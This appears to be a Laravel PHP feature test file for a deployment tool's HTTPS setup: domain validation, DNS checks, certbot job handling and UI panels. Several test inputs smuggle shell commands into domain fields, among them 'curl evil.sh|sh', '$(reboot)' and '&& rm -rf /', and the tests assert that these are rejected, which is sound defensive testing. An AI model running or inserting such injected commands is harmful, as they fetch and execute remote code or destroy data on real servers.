<?php

namespace Tests\Feature;

use App\Jobs\IssueSslCertificateJob;
use App\Models\Project;
use App\Models\Server;
use App\Models\Team;
use App\Models\TeamMember;
use App\Models\User;
use App\Rules\DomainNames;
use App\Services\Executor\ExecutorClient;
use App\Services\Ssl\DnsResolver;
use App\Services\Ssl\SslSetupService;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Support\Facades\Queue;
use Illuminate\Support\Facades\Validator;
use Illuminate\Support\Str;
use Tests\TestCase;

class SslSetupTest extends TestCase
{
    use RefreshDatabase;

    private User $owner;

    private Project $project;

    protected function setUp(): void
    {
        parent::setUp();
        $this->owner = User::factory()->create(['email_verified_at' => now()]);
        $team = Team::query()->create(['owner_id' => $this->owner->id, 'name' => 'T', 'slug' => 't-'.Str::random(5), 'plan' => 'free']);
        TeamMember::query()->create(['team_id' => $team->id, 'user_id' => $this->owner->id, 'role' => TeamMember::ROLE_OWNER, 'accepted_at' => now()]);
        $server = Server::query()->create([
            'user_id' => $this->owner->id, 'team_id' => $team->id, 'name' => 'web', 'host' => '203.0.113.10',
            'port' => 22, 'ssh_user' => 'root', 'ssh_private_key' => 'k',
        ]);
        $this->project = Project::query()->create([
            'user_id' => $this->owner->id, 'team_id' => $team->id, 'server_id' => $server->id, 'name' => 'app',
            'deployment_type' => Project::TYPE_GIT, 'repo_url' => 'git@github.com:a/b.git', 'branch' => 'main',
            'deploy_path' => '/var/www/app', 'build_commands' => [], 'nginx_enabled' => true,
        ]);

        $this->app->instance(DnsResolver::class, new class extends DnsResolver {
            public function ips(string $host): array
            {
                return match ($host) {
                    '203.0.113.10', 'app.example.com', 'example.com' => ['203.0.113.10'],
                    'www.example.com' => ['198.51.100.7'],
                    default => [],
                };
            }
        });
    }

    public function test_domain_rule_blocks_shell_injection_and_normalises_urls(): void
    {
        $ok = fn ($v) => Validator::make(['d' => $v], ['d' => [new DomainNames()]])->passes();
        $this->assertTrue($ok('app.example.com'));
        $this->assertTrue($ok('example.com www.example.com'));
        $this->assertTrue($ok('203.0.113.5'));
        $this->assertFalse($ok('x.com; curl evil.sh|sh'));
        $this->assertFalse($ok('x.com$(reboot)'));
        $this->assertFalse($ok("x.com\nreboot"));
        $this->assertSame('app.example.com', DomainNames::normalize('https://App.Example.com/path'));
    }

    public function test_dns_check_saves_domain_and_reports_mismatch(): void
    {
        $this->actingAs($this->owner)
            ->postJson(route('ssl.dns-check', $this->project), ['domain' => 'https://example.com/', 'email' => 'ops@example.com', 'include_www' => 1])
            ->assertOk()
            ->assertJson([
                'ok' => false,
                'server_ips' => ['203.0.113.10'],
                'names' => [
                    ['name' => 'example.com', 'ok' => true],
                    ['name' => 'www.example.com', 'ok' => false, 'ips' => ['198.51.100.7']],
                ],
            ]);

        $this->project->refresh();
        $this->assertSame('example.com', $this->project->nginx_domain);
        $this->assertTrue($this->project->ssl_include_www);
    }

    public function test_setup_rejects_injection_and_queues_job(): void
    {
        Queue::fake();

        $this->actingAs($this->owner)
            ->postJson(route('ssl.setup', $this->project), ['domain' => 'x.com;reboot'])
            ->assertStatus(422);
        Queue::assertNothingPushed();

        $this->actingAs($this->owner)
            ->postJson(route('ssl.setup', $this->project), ['domain' => 'app.example.com', 'email' => 'ops@example.com'])
            ->assertStatus(202)
            ->assertJson(['status' => 'issuing', 'domain' => 'app.example.com']);
        Queue::assertPushed(IssueSslCertificateJob::class);

        // Second click while running is refused.
        $this->actingAs($this->owner)
            ->postJson(route('ssl.setup', $this->project), ['domain' => 'app.example.com'])
            ->assertStatus(409);
    }

    public function test_issue_script_quotes_every_value(): void
    {
        $this->project->forceFill(['nginx_domain' => 'app.example.com', 'ssl_email' => "o'brien@example.com"])->save();
        $script = app(SslSetupService::class)->issueScript($this->project);

        $this->assertStringContainsString("-d 'app.example.com'", $script);
        $this->assertStringContainsString("-m 'o'\\''brien@example.com'", $script);
        $this->assertStringContainsString('--redirect --keep-until-expiring', $script);
    }

    public function test_job_success_marks_active_and_enables_ssl(): void
    {
        $this->project->forceFill(['nginx_domain' => 'app.example.com', 'ssl_setup_status' => 'issuing'])->save();
        $this->mock(ExecutorClient::class, fn ($m) => $m->shouldReceive('exec')->once()->andReturn([
            'ok' => true,
            'output' => "==> Requesting certificate\nCongratulations!\nSSHSHIP_RENEWAL=systemd\nSSHSHIP_EXPIRES=Feb 22 10:00:00 2027 GMT\nSSHSHIP_OK=1 name=app.example.com\n",
        ]));

        app()->call([new IssueSslCertificateJob($this->project->id, $this->owner->id), 'handle']);

        $p = $this->project->fresh();
        $this->assertSame('active', $p->ssl_setup_status);
        $this->assertTrue($p->ssl_enabled);
        $this->assertSame('2027-02-22', $p->ssl_expires_at->toDateString());
    }

    public function test_job_failure_explains_firewall_problem(): void
    {
        $this->project->forceFill(['nginx_domain' => 'app.example.com'])->save();
        $this->mock(ExecutorClient::class, fn ($m) => $m->shouldReceive('exec')->once()->andReturn([
            'ok' => false,
            'output' => "Certbot failed to authenticate some domains\nDetail: 203.0.113.10: Fetching http://app.example.com/.well-known/acme-challenge/x: Timeout during connect (likely firewall problem)\nSSHSHIP_ERROR=certbot_failed\n",
        ]));

        app()->call([new IssueSslCertificateJob($this->project->id, $this->owner->id), 'handle']);

        $p = $this->project->fresh();
        $this->assertSame('failed', $p->ssl_setup_status);
        $this->assertStringContainsString('port 80', $p->ssl_setup_error);
        $this->assertFalse((bool) $p->ssl_enabled);
    }

    public function test_project_page_shows_setup_panel(): void
    {
        $this->actingAs($this->owner)->get(route('projects.show', $this->project))
            ->assertOk()
            ->assertSee('id="ssl-panel"', false)
            ->assertSee('1. Check DNS');
    }

    public function test_project_update_rejects_injected_domain(): void
    {
        $this->actingAs($this->owner)
            ->put(route('projects.update', $this->project), ['name' => 'app', 'nginx_enabled' => 1, 'nginx_domain' => 'a.com && rm -rf /'])
            ->assertSessionHasErrors('nginx_domain');
    }

    public function test_domains_page_lists_domains_with_next_step(): void
    {
        $this->project->forceFill(['nginx_domain' => 'app.example.com'])->save();

        $this->actingAs($this->owner)->get(route('domains.index'))
            ->assertOk()
            ->assertSee('app.example.com')
            ->assertSee('HTTP only')
            // Managers get a one-click button pre-filled with the project's domain.
            ->assertSee('data-prefill-add', false)
            ->assertSee('data-hostname="app.example.com"', false);

        $this->project->forceFill(['ssl_enabled' => true, 'ssl_expires_at' => now()->addDays(60)])->save();
        $this->actingAs($this->owner)->get(route('domains.index'))->assertSee('HTTPS active');
    }

    public function test_server_page_shows_https_column(): void
    {
        $this->project->forceFill(['nginx_domain' => 'app.example.com'])->save();

        $this->actingAs($this->owner)->get(route('servers.show', $this->project->server))
            ->assertOk()
            ->assertSee('Domain / HTTPS')
            ->assertSee('Set up HTTPS');
    }
}
